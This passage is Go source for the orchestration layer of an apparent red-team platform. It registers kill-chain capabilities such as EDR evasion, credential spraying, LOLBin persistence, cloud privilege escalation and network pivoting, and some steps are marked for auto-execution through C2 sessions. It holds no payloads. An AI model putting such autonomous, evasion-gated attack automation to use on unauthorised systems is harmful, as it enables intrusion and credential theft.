package integration

import (
	"context"
	"fmt"
	"log/slog"
	"strings"
	"sync"
	"time"

	"github.com/BaaRai/NeuroArtex/adpath"
	"github.com/BaaRai/NeuroArtex/burp"
	"github.com/BaaRai/NeuroArtex/cloudattack"
	"github.com/BaaRai/NeuroArtex/credint"
	"github.com/BaaRai/NeuroArtex/evasion"
	"github.com/BaaRai/NeuroArtex/execx"
	"github.com/BaaRai/NeuroArtex/lolbins"
	"github.com/BaaRai/NeuroArtex/oob"
)

// Phase identifies a kill chain phase.
type Phase string

const (
	PhaseReconnaissance Phase = "reconnaissance"
	PhaseWeaponization  Phase = "weaponization"
	PhaseDelivery       Phase = "delivery"
	PhaseExploitation   Phase = "exploitation"
	PhaseInstallation   Phase = "installation"
	PhaseC2             Phase = "c2"
	PhaseActions        Phase = "actions_on_objectives"
	PhaseCleanup        Phase = "cleanup"
)

// WorkerType identifies the type of worker executing a task.
type WorkerType string

const (
	WorkerExploit     WorkerType = "exploit"
	WorkerC2          WorkerType = "c2"
	WorkerEvasion     WorkerType = "evasion"
	WorkerPersistence WorkerType = "persistence"
	WorkerRecon       WorkerType = "recon"
	WorkerADAttack    WorkerType = "ad_attack"
	WorkerInfra       WorkerType = "infra"
	WorkerWebExploit  WorkerType = "web_exploit"
	WorkerPivot       WorkerType = "pivot"
	WorkerCloud       WorkerType = "cloud"
)

// MemoryManager is a minimal in-process memory store.
type MemoryManager struct {
	mu      sync.RWMutex
	entries map[string]MemoryEntry
}

type MemType string

const MemFinding MemType = "finding"

type MemoryEntry struct {
	ID           string      `json:"id"`
	EngagementID string      `json:"engagement_id"`
	Type         MemType     `json:"type"`
	Tags         []string    `json:"tags"`
	Key          string      `json:"key"`
	Value        interface{} `json:"value"`
	UpdatedAt    time.Time   `json:"updated_at"`
}

type MemoryQuery struct {
	EngagementID string   `json:"engagement_id"`
	Tags         []string `json:"tags"`
	Limit        int      `json:"limit"`
}

func NewMemoryManager() *MemoryManager {
	return &MemoryManager{entries: make(map[string]MemoryEntry)}
}

func (m *MemoryManager) Remember(e MemoryEntry) (string, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	e.UpdatedAt = time.Now()
	m.entries[e.ID] = e
	return e.ID, nil
}

func (m *MemoryManager) Recall(q MemoryQuery) ([]MemoryEntry, error) {
	m.mu.RLock()
	defer m.mu.RUnlock()
	var out []MemoryEntry
	for _, e := range m.entries {
		if q.EngagementID != "" && e.EngagementID != q.EngagementID {
			continue
		}
		out = append(out, e)
		if q.Limit > 0 && len(out) >= q.Limit {
			break
		}
	}
	return out, nil
}

// CapabilityName identifies a registered offensive capability.
type CapabilityName string

const (
	CapPayloadFactory   CapabilityName = "payload_factory"
	CapEDREvasion       CapabilityName = "edr_evasion"
	CapADPath           CapabilityName = "ad_attack_path"
	CapCredentialIntel  CapabilityName = "credential_intel"
	CapAPIFuzzer        CapabilityName = "api_fuzzer"
	CapTrafficMod       CapabilityName = "traffic_mod"
	CapAutoPivot        CapabilityName = "auto_pivot"
	CapLOLBins          CapabilityName = "lolbins"
	CapContainerExploit CapabilityName = "container_exploit"
	CapCloudPrivesc     CapabilityName = "cloud_privesc"
	CapOOB              CapabilityName = "oob"
	CapBurpBridge       CapabilityName = "burp_bridge"
)

// AllCapabilities is the ordered list of every capability the system knows about.
var AllCapabilities = []CapabilityName{
	CapPayloadFactory, CapEDREvasion, CapADPath, CapCredentialIntel,
	CapAPIFuzzer, CapTrafficMod, CapAutoPivot, CapLOLBins,
	CapContainerExploit, CapCloudPrivesc, CapOOB, CapBurpBridge,
}

// CapabilityConfig controls which offensive capabilities are active for an
// engagement. It maps 1:1 to the frontend Engagement Settings page.
type CapabilityConfig struct {
	EnablePayloadFactory   bool `json:"enable_payload_factory"`
	EnableEDREvasion       bool `json:"enable_edr_evasion"`
	EnableADPath           bool `json:"enable_ad_path"`
	EnableCredentialIntel  bool `json:"enable_credential_intel"`
	EnableAPIFuzzer        bool `json:"enable_api_fuzzer"`
	EnableTrafficMod       bool `json:"enable_traffic_mod"`
	EnableAutoPivot        bool `json:"enable_auto_pivot"`
	EnableLOLBins          bool `json:"enable_lolbins"`
	EnableContainerExploit bool `json:"enable_container_exploit"`
	EnableCloudPrivesc     bool `json:"enable_cloud_privesc"`
	EnableOOB              bool `json:"enable_oob"`
	EnableBurpBridge       bool `json:"enable_burp_bridge"`

	// AutoSelectCapability lets the kill chain planner decide which
	// capabilities to invoke based on the target context.
	AutoSelectCapability bool `json:"auto_select_capability"`

	// MaxEvasionScore is the minimum acceptable EDR evasion score (0-100)
	// before the system proceeds with execution. 0 disables the check.
	MaxEvasionScore int `json:"max_evasion_score"`
}

// DefaultConfig returns a config with safe defaults: everything off except
// OOB (which is passive) and auto-select.
func DefaultConfig() CapabilityConfig {
	return CapabilityConfig{
		AutoSelectCapability: true,
		EnableOOB:            true,
		MaxEvasionScore:      0,
	}
}

// IsEnabled checks whether a named capability is turned on.
func (c CapabilityConfig) IsEnabled(name CapabilityName) bool {
	switch name {
	case CapPayloadFactory:
		return c.EnablePayloadFactory
	case CapEDREvasion:
		return c.EnableEDREvasion
	case CapADPath:
		return c.EnableADPath
	case CapCredentialIntel:
		return c.EnableCredentialIntel
	case CapAPIFuzzer:
		return c.EnableAPIFuzzer
	case CapTrafficMod:
		return c.EnableTrafficMod
	case CapAutoPivot:
		return c.EnableAutoPivot
	case CapLOLBins:
		return c.EnableLOLBins
	case CapContainerExploit:
		return c.EnableContainerExploit
	case CapCloudPrivesc:
		return c.EnableCloudPrivesc
	case CapOOB:
		return c.EnableOOB
	case CapBurpBridge:
		return c.EnableBurpBridge
	default:
		return false
	}
}

// --------------------------------------------------------------------------
// Capability descriptors
// --------------------------------------------------------------------------

// Capability describes a single offensive capability for the registry.
type Capability struct {
	Name        CapabilityName `json:"name"`
	Description string         `json:"description"`
	Phases      []string       `json:"phases"`
	WorkerTypes []string       `json:"worker_types"`
	Tags        []string       `json:"tags"`
}

// capabilityMeta is the static metadata for all known capabilities.
var capabilityMeta = map[CapabilityName]Capability{
	CapPayloadFactory: {
		Name:        CapPayloadFactory,
		Description: "Polymorphic payload generation with encoding chains and format packing",
		Phases:      []string{string(PhaseWeaponization), string(PhaseDelivery), string(PhaseInstallation)},
		WorkerTypes: []string{string(WorkerExploit), string(WorkerC2), string(WorkerEvasion)},
		Tags:        []string{"payload", "shellcode", "evasion", "encoding"},
	},
	CapEDREvasion: {
		Name:        CapEDREvasion,
		Description: "EDR evasion scoring with technique matching against 8 vendor profiles",
		Phases:      []string{string(PhaseExploitation), string(PhaseInstallation), string(PhaseActions)},
		WorkerTypes: []string{string(WorkerExploit), string(WorkerEvasion), string(WorkerPersistence)},
		Tags:        []string{"edr", "evasion", "stealth", "syscall"},
	},
	CapADPath: {
		Name:        CapADPath,
		Description: "Active Directory attack path analysis with BloodHound integration",
		Phases:      []string{string(PhaseReconnaissance), string(PhaseExploitation), string(PhaseActions)},
		WorkerTypes: []string{string(WorkerRecon), string(WorkerADAttack), string(WorkerExploit)},
		Tags:        []string{"ad", "bloodhound", "kerberos", "adcs", "domain"},
	},
	CapCredentialIntel: {
		Name:        CapCredentialIntel,
		Description: "Credential correlation, smart spray with lockout awareness, certificate abuse",
		Phases:      []string{string(PhaseExploitation), string(PhaseActions)},
		WorkerTypes: []string{string(WorkerExploit), string(WorkerADAttack), string(WorkerInfra)},
		Tags:        []string{"credentials", "spray", "adcs", "tokens", "correlation"},
	},
	CapAPIFuzzer: {
		Name:        CapAPIFuzzer,
		Description: "Schema-aware API fuzzing with mutation engine and anomaly detection",
		Phases:      []string{string(PhaseReconnaissance), string(PhaseExploitation)},
		WorkerTypes: []string{string(WorkerWebExploit), string(WorkerExploit), string(WorkerRecon)},
		Tags:        []string{"api", "fuzzing", "openapi", "graphql", "mutation"},
	},
	CapTrafficMod: {
		Name:        CapTrafficMod,
		Description: "Real-time traffic interception and modification for exploitation",
		Phases:      []string{string(PhaseExploitation), string(PhaseActions)},
		WorkerTypes: []string{string(WorkerWebExploit), string(WorkerExploit)},
		Tags:        []string{"proxy", "intercept", "jwt", "session", "smuggling"},
	},
	CapAutoPivot: {
		Name:        CapAutoPivot,
		Description: "Autonomous network pivoting with route planning and tunnel management",
		Phases:      []string{string(PhaseReconnaissance), string(PhaseExploitation), string(PhaseActions)},
		WorkerTypes: []string{string(WorkerPivot), string(WorkerInfra), string(WorkerC2)},
		Tags:        []string{"pivot", "lateral", "tunnel", "socks", "network"},
	},
	CapLOLBins: {
		Name:        CapLOLBins,
		Description: "Living off the Land binary catalog with stealth-first execution",
		Phases:      []string{string(PhaseExploitation), string(PhaseInstallation), string(PhaseActions)},
		WorkerTypes: []string{string(WorkerExploit), string(WorkerPersistence), string(WorkerEvasion)},
		Tags:        []string{"lolbin", "stealth", "living-off-the-land", "bypass"},
	},
	CapContainerExploit: {
		Name:        CapContainerExploit,
		Description: "Container escape vectors and Kubernetes cluster exploitation",
		Phases:      []string{string(PhaseExploitation), string(PhaseActions)},
		WorkerTypes: []string{string(WorkerInfra), string(WorkerExploit), string(WorkerCloud)},
		Tags:        []string{"container", "k8s", "docker", "escape", "rbac"},
	},
	CapCloudPrivesc: {
		Name:        CapCloudPrivesc,
		Description: "Automated cloud privilege escalation chains for AWS, Azure, GCP",
		Phases:      []string{string(PhaseReconnaissance), string(PhaseExploitation), string(PhaseActions)},
		WorkerTypes: []string{string(WorkerCloud), string(WorkerExploit), string(WorkerRecon)},
		Tags:        []string{"aws", "azure", "gcp", "privesc", "cloud", "iam"},
	},
	CapOOB: {
		Name:        CapOOB,
		Description: "Out-of-band interaction server for blind vulnerability confirmation",
		Phases:      []string{string(PhaseExploitation), string(PhaseActions)},
		WorkerTypes: []string{string(WorkerExploit), string(WorkerWebExploit), string(WorkerRecon)},
		Tags:        []string{"oob", "blind", "ssrf", "xxe", "callback"},
	},
	CapBurpBridge: {
		Name:        CapBurpBridge,
		Description: "Burp Suite Professional integration via REST API",
		Phases:      []string{string(PhaseReconnaissance), string(PhaseExploitation)},
		WorkerTypes: []string{string(WorkerWebExploit), string(WorkerRecon)},
		Tags:        []string{"burp", "scanner", "proxy", "intruder"},
	},
}

// --------------------------------------------------------------------------
// Capability Registry
// --------------------------------------------------------------------------

// CapabilityRegistry holds all registered capabilities and answers queries
// from workers and the planner about what is available.
type CapabilityRegistry struct {
	mu     sync.RWMutex
	config CapabilityConfig
	logger *slog.Logger
}

// NewRegistry creates a registry with the given config.
func NewRegistry(cfg CapabilityConfig, logger *slog.Logger) *CapabilityRegistry {
	return &CapabilityRegistry{config: cfg, logger: logger}
}

// UpdateConfig replaces the active config (e.g. after the user changes
// engagement settings in the frontend).
func (r *CapabilityRegistry) UpdateConfig(cfg CapabilityConfig) {
	r.mu.Lock()
	r.config = cfg
	r.mu.Unlock()
}

// Config returns a snapshot of the current config.
func (r *CapabilityRegistry) Config() CapabilityConfig {
	r.mu.RLock()
	defer r.mu.RUnlock()
	return r.config
}

// IsAvailable reports whether a capability is enabled in the current config.
func (r *CapabilityRegistry) IsAvailable(name CapabilityName) bool {
	r.mu.RLock()
	defer r.mu.RUnlock()
	return r.config.IsEnabled(name)
}

// ForWorkerType returns every enabled capability that is relevant to the
// given worker type.
func (r *CapabilityRegistry) ForWorkerType(wt WorkerType) []Capability {
	r.mu.RLock()
	cfg := r.config
	r.mu.RUnlock()

	var out []Capability
	target := string(wt)
	for _, name := range AllCapabilities {
		if !cfg.IsEnabled(name) {
			continue
		}
		meta, ok := capabilityMeta[name]
		if !ok {
			continue
		}
		for _, w := range meta.WorkerTypes {
			if w == target {
				out = append(out, meta)
				break
			}
		}
	}
	return out
}

// ForPhase returns every enabled capability that participates in the given
// kill-chain phase.
func (r *CapabilityRegistry) ForPhase(phase Phase) []Capability {
	r.mu.RLock()
	cfg := r.config
	r.mu.RUnlock()

	var out []Capability
	target := string(phase)
	for _, name := range AllCapabilities {
		if !cfg.IsEnabled(name) {
			continue
		}
		meta, ok := capabilityMeta[name]
		if !ok {
			continue
		}
		for _, p := range meta.Phases {
			if p == target {
				out = append(out, meta)
				break
			}
		}
	}
	return out
}

// Enabled returns the list of all currently enabled capabilities.
func (r *CapabilityRegistry) Enabled() []Capability {
	r.mu.RLock()
	cfg := r.config
	r.mu.RUnlock()

	var out []Capability
	for _, name := range AllCapabilities {
		if cfg.IsEnabled(name) {
			if meta, ok := capabilityMeta[name]; ok {
				out = append(out, meta)
			}
		}
	}
	return out
}

// --------------------------------------------------------------------------
// Offensive Capabilities — the bridge to concrete engines
// --------------------------------------------------------------------------

// NativeExecutor runs a command on a native C2 session. It is the seam that
// lets the AD and cloud engines drive real target commands through a beacon
// instead of fabricating a result. nil means native execution is not wired.
type NativeExecutor func(ctx context.Context, c2Name, session, command string) (output string, exitCode int, err error)

// OffensiveCapabilities holds live instances of every offensive engine.
// Workers call methods on this struct; it checks the registry before
// dispatching to the underlying package.
type OffensiveCapabilities struct {
	EDR     *evasion.EDREngine
	ADPath  *adpath.ADPathEngine
	CredInt *credint.CredIntelEngine
	LOLBins *lolbins.Catalog
	Cloud   *cloudattack.CloudEngine
	OOB     *oob.Store
	Burp    *burp.BurpBridge

	// Native executes commands on a native C2 session (wired by the server
	// through the C2 bridge). When nil, AD/cloud execution is unavailable.
	Native NativeExecutor

	Registry *CapabilityRegistry
	Memory   *MemoryManager
	Logger   *slog.Logger
}

// NewOffensiveCapabilities initialises every engine and returns the umbrella.
func NewOffensiveCapabilities(cfg CapabilityConfig, mem *MemoryManager, logger *slog.Logger) *OffensiveCapabilities {
	return &OffensiveCapabilities{
		EDR:      evasion.NewEDREngine(),
		ADPath:   adpath.New(),
		CredInt:  credint.New(),
		LOLBins:  lolbins.NewCatalog(),
		Cloud:    cloudattack.NewCloudEngine(),
		OOB:      nil, // created separately when OOB is enabled, needs config
		Burp:     burp.NewBurpBridge(),
		Registry: NewRegistry(cfg, logger),
		Memory:   mem,
		Logger:   logger,
	}
}

// --------------------------------------------------------------------------
// CapabilityResult — unified result from any capability execution
// --------------------------------------------------------------------------

// CapabilityResult is the unified return type from ExecuteCapability.
type CapabilityResult struct {
	Capability  CapabilityName         `json:"capability"`
	Success     bool                   `json:"success"`
	Findings    []Finding              `json:"findings,omitempty"`
	Suggestions []SuggestedAction      `json:"suggestions,omitempty"`
	Data        map[string]interface{} `json:"data,omitempty"`
	Error       string                 `json:"error,omitempty"`
	Duration    time.Duration          `json:"duration"`
}

// Finding is a single result item from a capability.
type Finding struct {
	Type        string `json:"type"`
	Severity    string `json:"severity"`
	Title       string `json:"title"`
	Description string `json:"description"`
	Evidence    string `json:"evidence,omitempty"`
	MitreID     string `json:"mitre_id,omitempty"`
}

// SuggestedAction is an action a capability recommends as a next step.
type SuggestedAction struct {
	Capability  CapabilityName `json:"capability"`
	Action      string         `json:"action"`
	Reason      string         `json:"reason"`
	Priority    int            `json:"priority"`
	AutoExecute bool           `json:"auto_execute"`
}

// --------------------------------------------------------------------------
// WorkerCapabilityBridge — interface that workers use
// --------------------------------------------------------------------------

// TaskContext carries execution context from the worker to the bridge.
type TaskContext struct {
	EngagementID string                 `json:"engagement_id"`
	TaskID       string                 `json:"task_id"`
	WorkerType   WorkerType             `json:"worker_type"`
	TargetHost   string                 `json:"target_host"`
	TargetOS     string                 `json:"target_os"`
	Phase        Phase                  `json:"phase"`
	Tags         []string               `json:"tags"`
	Params       map[string]interface{} `json:"params"`
}

// Action describes a concrete action a worker is about to take.
type Action struct {
	Name       string                 `json:"name"`
	WorkerType WorkerType             `json:"worker_type"`
	TargetHost string                 `json:"target_host"`
	Technique  string                 `json:"technique"`
	Params     map[string]interface{} `json:"params"`
}

// ValidationResult is returned by pre-execution validation.
type ValidationResult struct {
	Approved      bool              `json:"approved"`
	EvasionScore  int               `json:"evasion_score,omitempty"`
	Warnings      []string          `json:"warnings,omitempty"`
	Alternatives  []SuggestedAction `json:"alternatives,omitempty"`
	BlockedReason string            `json:"blocked_reason,omitempty"`
}

// WorkerCapabilityBridge is the interface that every worker can use to
// query and invoke offensive capabilities during task execution.
type WorkerCapabilityBridge interface {
	GetAvailableCapabilities(workerType WorkerType) []Capability
	ExecuteCapability(name CapabilityName, ctx TaskContext) (*CapabilityResult, error)
	SuggestCapabilities(ctx TaskContext) []SuggestedAction
	ValidatePreExecution(action Action) (*ValidationResult, error)
}

// Verify interface compliance.
var _ WorkerCapabilityBridge = (*OffensiveCapabilities)(nil)

// GetAvailableCapabilities returns capabilities relevant to the worker type.
func (oc *OffensiveCapabilities) GetAvailableCapabilities(wt WorkerType) []Capability {
	return oc.Registry.ForWorkerType(wt)
}

// ExecuteCapability dispatches to the right engine based on name.
func (oc *OffensiveCapabilities) ExecuteCapability(name CapabilityName, ctx TaskContext) (*CapabilityResult, error) {
	if !oc.Registry.IsAvailable(name) {
		return nil, fmt.Errorf("capability %s is not enabled", name)
	}

	start := time.Now()
	result := &CapabilityResult{Capability: name, Data: make(map[string]interface{})}

	memKey := fmt.Sprintf("cap:%s:%s:%s", name, ctx.EngagementID, ctx.TargetHost)
	if oc.Memory != nil {
		existing, err := oc.Memory.Recall(MemoryQuery{
			EngagementID: ctx.EngagementID,
			Tags:         []string{string(name), ctx.TargetHost},
			Limit:        1,
		})
		if err == nil && len(existing) > 0 {
			age := time.Since(existing[0].UpdatedAt)
			if age < 10*time.Minute {
				oc.Logger.Info("capability result cached in memory", "capability", name, "age", age, "key", memKey)
				result.Success = true
				result.Data["from_memory"] = true
				result.Data["cached_at"] = existing[0].UpdatedAt
				result.Duration = time.Since(start)
				return result, nil
			}
		}
	}

	switch name {
	case CapPayloadFactory:
		result = oc.execPayloadFactory(ctx)
	case CapEDREvasion:
		result = oc.execEDREvasion(ctx)
	case CapADPath:
		result = oc.execADPath(ctx)
	case CapCredentialIntel:
		result = oc.execCredentialIntel(ctx)
	case CapAPIFuzzer:
		result = oc.execAPIFuzzer(ctx)
	case CapTrafficMod:
		result = oc.execTrafficMod(ctx)
	case CapAutoPivot:
		result = oc.execAutoPivot(ctx)
	case CapLOLBins:
		result = oc.execLOLBins(ctx)
	case CapContainerExploit:
		result = oc.execContainerExploit(ctx)
	case CapCloudPrivesc:
		result = oc.execCloudPrivesc(ctx)
	case CapOOB:
		result = oc.execOOB(ctx)
	case CapBurpBridge:
		result = oc.execBurpBridge(ctx)
	default:
		return nil, fmt.Errorf("unknown capability: %s", name)
	}

	result.Duration = time.Since(start)

	if oc.Memory != nil && result.Success {
		_, _ = oc.Memory.Remember(MemoryEntry{
			ID:           memKey,
			EngagementID: ctx.EngagementID,
			Type:         MemFinding,
			Tags:         []string{string(name), ctx.TargetHost},
			Key:          fmt.Sprintf("capability=%s findings=%d", name, len(result.Findings)),
			Value:        result.Findings,
		})
	}

	return result, nil
}

// SuggestCapabilities examines the task context and recommends capabilities
// that would be useful at this point.
func (oc *OffensiveCapabilities) SuggestCapabilities(ctx TaskContext) []SuggestedAction {
	var suggestions []SuggestedAction

	available := oc.Registry.ForPhase(ctx.Phase)
	for _, cap := range available {
		matched := false
		for _, w := range cap.WorkerTypes {
			if w == string(ctx.WorkerType) {
				matched = true
				break
			}
		}
		if !matched {
			continue
		}

		suggestion := oc.scoreSuggestion(cap, ctx)
		if suggestion != nil {
			suggestions = append(suggestions, *suggestion)
		}
	}

	// Sort by priority (higher first) — simple insertion sort, list is small.
	for i := 1; i < len(suggestions); i++ {
		for j := i; j > 0 && suggestions[j].Priority > suggestions[j-1].Priority; j-- {
			suggestions[j], suggestions[j-1] = suggestions[j-1], suggestions[j]
		}
	}

	return suggestions
}

// ValidatePreExecution checks whether an action should proceed, consulting
// the EDR evasion engine and other safety checks.
func (oc *OffensiveCapabilities) ValidatePreExecution(action Action) (*ValidationResult, error) {
	result := &ValidationResult{Approved: true}

	if !oc.Registry.IsAvailable(CapEDREvasion) {
		return result, nil
	}

	cfg := oc.Registry.Config()
	if cfg.MaxEvasionScore <= 0 {
		return result, nil
	}

	profile := oc.EDR.GetProfile(action.TargetHost)
	if profile == nil {
		result.Warnings = append(result.Warnings, "no EDR profile detected for target; proceeding without score")
		return result, nil
	}

	score := oc.EDR.Score(action.Technique, profile.Name)
	scoreInt := int(score.Score * 100)
	result.EvasionScore = scoreInt

	if scoreInt < cfg.MaxEvasionScore {
		result.Approved = false
		result.BlockedReason = fmt.Sprintf(
			"evasion score %d is below threshold %d for %s against %s",
			scoreInt, cfg.MaxEvasionScore, action.Technique, profile.Name,
		)

		if oc.Registry.IsAvailable(CapLOLBins) {
			env := lolbins.EnvironmentInfo{OS: action.TargetHost}
			matches := oc.LOLBins.Match(env, lolbins.PurposeExecution)
			for _, m := range matches {
				if m.Binary.Detection == lolbins.DetectLow {
					result.Alternatives = append(result.Alternatives, SuggestedAction{
						Capability:  CapLOLBins,
						Action:      fmt.Sprintf("use LOLBin %s instead", m.Binary.Name),
						Reason:      "lower detection risk",
						Priority:    8,
						AutoExecute: false,
					})
				}
			}
		}
	}

	return result, nil
}

// --------------------------------------------------------------------------
// Kill Chain Phase Hooks
// --------------------------------------------------------------------------

// PhaseHook is called by the kill chain planner when entering a phase.
// It returns suggestions and auto-executed results for capabilities that
// should fire at this phase.
type PhaseHookResult struct {
	AutoResults []*CapabilityResult `json:"auto_results,omitempty"`
	Suggestions []SuggestedAction   `json:"suggestions,omitempty"`
}

// OnPhase dispatches to the appropriate phase hook.
func (oc *OffensiveCapabilities) OnPhase(phase Phase, ctx TaskContext) *PhaseHookResult {
	ctx.Phase = phase
	switch phase {
	case PhaseReconnaissance:
		return oc.onReconnaissance(ctx)
	case PhaseWeaponization:
		return oc.onWeaponization(ctx)
	case PhaseDelivery:
		return oc.onDelivery(ctx)
	case PhaseExploitation:
		return oc.onExploitation(ctx)
	case PhaseInstallation:
		return oc.onInstallation(ctx)
	case PhaseC2:
		return oc.onC2(ctx)
	case PhaseActions:
		return oc.onActions(ctx)
	default:
		return &PhaseHookResult{}
	}
}

func (oc *OffensiveCapabilities) onReconnaissance(ctx TaskContext) *PhaseHookResult {
	result := &PhaseHookResult{}

	if oc.Registry.IsAvailable(CapAutoPivot) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapAutoPivot, Action: "map_network",
			Reason: "discover internal topology from compromised host", Priority: 9,
		})
	}
	if oc.Registry.IsAvailable(CapAPIFuzzer) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapAPIFuzzer, Action: "discover_endpoints",
			Reason: "enumerate undocumented API endpoints", Priority: 7,
		})
	}
	if oc.Registry.IsAvailable(CapADPath) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapADPath, Action: "ingest_bloodhound",
			Reason: "build AD attack graph from BloodHound data", Priority: 8,
		})
	}
	if oc.Registry.IsAvailable(CapCloudPrivesc) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapCloudPrivesc, Action: "detect_provider",
			Reason: "detect cloud provider and enumerate permissions", Priority: 7,
		})
	}
	if oc.Registry.IsAvailable(CapBurpBridge) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapBurpBridge, Action: "import_sitemap",
			Reason: "import Burp site map for target coverage", Priority: 6,
		})
	}

	return result
}

func (oc *OffensiveCapabilities) onWeaponization(ctx TaskContext) *PhaseHookResult {
	result := &PhaseHookResult{}

	if oc.Registry.IsAvailable(CapPayloadFactory) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapPayloadFactory, Action: "generate",
			Reason: "generate payload with polymorphic encoding", Priority: 9,
		})
	}
	if oc.Registry.IsAvailable(CapEDREvasion) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapEDREvasion, Action: "score_payload",
			Reason: "evaluate payload evasion against target EDR", Priority: 8,
			AutoExecute: true,
		})
	}
	if oc.Registry.IsAvailable(CapLOLBins) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapLOLBins, Action: "match_stealth",
			Reason: "find LOLBin alternatives to reduce detection", Priority: 7,
		})
	}

	return result
}

func (oc *OffensiveCapabilities) onDelivery(ctx TaskContext) *PhaseHookResult {
	result := &PhaseHookResult{}

	if oc.Registry.IsAvailable(CapEDREvasion) {
		r, err := oc.ExecuteCapability(CapEDREvasion, ctx)
		if err == nil {
			result.AutoResults = append(result.AutoResults, r)
		}
	}
	if oc.Registry.IsAvailable(CapOOB) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapOOB, Action: "generate_callback",
			Reason: "generate OOB URL for blind delivery confirmation", Priority: 8,
			AutoExecute: true,
		})
	}

	return result
}

func (oc *OffensiveCapabilities) onExploitation(ctx TaskContext) *PhaseHookResult {
	result := &PhaseHookResult{}

	if oc.Registry.IsAvailable(CapAPIFuzzer) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapAPIFuzzer, Action: "fuzz_endpoint",
			Reason: "schema-aware fuzzing of discovered endpoints", Priority: 8,
		})
	}
	if oc.Registry.IsAvailable(CapTrafficMod) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapTrafficMod, Action: "intercept",
			Reason: "intercept and modify traffic for exploitation", Priority: 7,
		})
	}
	if oc.Registry.IsAvailable(CapOOB) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapOOB, Action: "check_interactions",
			Reason: "poll for OOB callbacks to confirm blind vulns", Priority: 9,
			AutoExecute: true,
		})
	}
	if oc.Registry.IsAvailable(CapContainerExploit) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapContainerExploit, Action: "check_escape",
			Reason: "detect container escape vectors in current env", Priority: 7,
		})
	}
	if oc.Registry.IsAvailable(CapCloudPrivesc) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapCloudPrivesc, Action: "find_privesc",
			Reason: "enumerate cloud privilege escalation paths", Priority: 7,
		})
	}

	return result
}

func (oc *OffensiveCapabilities) onInstallation(ctx TaskContext) *PhaseHookResult {
	result := &PhaseHookResult{}

	if oc.Registry.IsAvailable(CapPayloadFactory) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapPayloadFactory, Action: "generate_persistence",
			Reason: "create persistence payload with evasion", Priority: 9,
		})
	}
	if oc.Registry.IsAvailable(CapLOLBins) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapLOLBins, Action: "chain_persist",
			Reason: "chain LOLBins for file-less persistence", Priority: 8,
		})
	}

	return result
}

func (oc *OffensiveCapabilities) onC2(ctx TaskContext) *PhaseHookResult {
	result := &PhaseHookResult{}

	if oc.Registry.IsAvailable(CapBurpBridge) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapBurpBridge, Action: "import_findings",
			Reason: "sync Burp scan findings into engagement", Priority: 6,
		})
	}
	if oc.Registry.IsAvailable(CapAutoPivot) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapAutoPivot, Action: "suggest_next_move",
			Reason: "plan next lateral movement from C2 session", Priority: 8,
		})
	}

	return result
}

func (oc *OffensiveCapabilities) onActions(ctx TaskContext) *PhaseHookResult {
	result := &PhaseHookResult{}

	if oc.Registry.IsAvailable(CapCredentialIntel) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapCredentialIntel, Action: "correlate",
			Reason: "correlate dumped credentials across services", Priority: 9,
			AutoExecute: true,
		})
	}
	if oc.Registry.IsAvailable(CapADPath) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapADPath, Action: "find_path_to_da",
			Reason: "compute shortest path to Domain Admin", Priority: 9,
		})
	}
	if oc.Registry.IsAvailable(CapContainerExploit) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapContainerExploit, Action: "enum_k8s",
			Reason: "enumerate K8s cluster from compromised pod", Priority: 7,
		})
	}
	if oc.Registry.IsAvailable(CapCloudPrivesc) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapCloudPrivesc, Action: "execute_chain",
			Reason: "execute cloud privilege escalation chain", Priority: 8,
		})
	}
	if oc.Registry.IsAvailable(CapAutoPivot) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapAutoPivot, Action: "plan_route",
			Reason: "plan pivot route to high-value targets", Priority: 8,
		})
	}
	if oc.Registry.IsAvailable(CapCredentialIntel) {
		result.Suggestions = append(result.Suggestions, SuggestedAction{
			Capability: CapCredentialIntel, Action: "smart_spray",
			Reason: "spray correlated credentials with lockout awareness", Priority: 7,
		})
	}

	return result
}

// --------------------------------------------------------------------------
// TaskEnhancer — wraps task execution to inject capabilities
// --------------------------------------------------------------------------

// TaskEnhancer modifies task execution by injecting capability checks at
// strategic points. Workers call its methods before/after their own logic.
type TaskEnhancer struct {
	caps *OffensiveCapabilities
}

// NewTaskEnhancer creates a task enhancer from the offensive capabilities.
func NewTaskEnhancer(caps *OffensiveCapabilities) *TaskEnhancer {
	return &TaskEnhancer{caps: caps}
}

// BeforeExploit runs pre-checks before an exploit worker executes.
// Returns false if the action should be blocked.
func (te *TaskEnhancer) BeforeExploit(action Action) (*ValidationResult, error) {
	return te.caps.ValidatePreExecution(action)
}

// AfterInitialAccess runs after initial access is gained. It suggests
// pivot routes, container escapes, and cloud enumeration.
func (te *TaskEnhancer) AfterInitialAccess(ctx TaskContext) []SuggestedAction {
	var suggestions []SuggestedAction

	if te.caps.Registry.IsAvailable(CapAutoPivot) {
		suggestions = append(suggestions, SuggestedAction{
			Capability: CapAutoPivot, Action: "map_and_plan",
			Reason: "map network and plan pivot routes from new access", Priority: 10,
		})
	}
	if te.caps.Registry.IsAvailable(CapContainerExploit) {
		suggestions = append(suggestions, SuggestedAction{
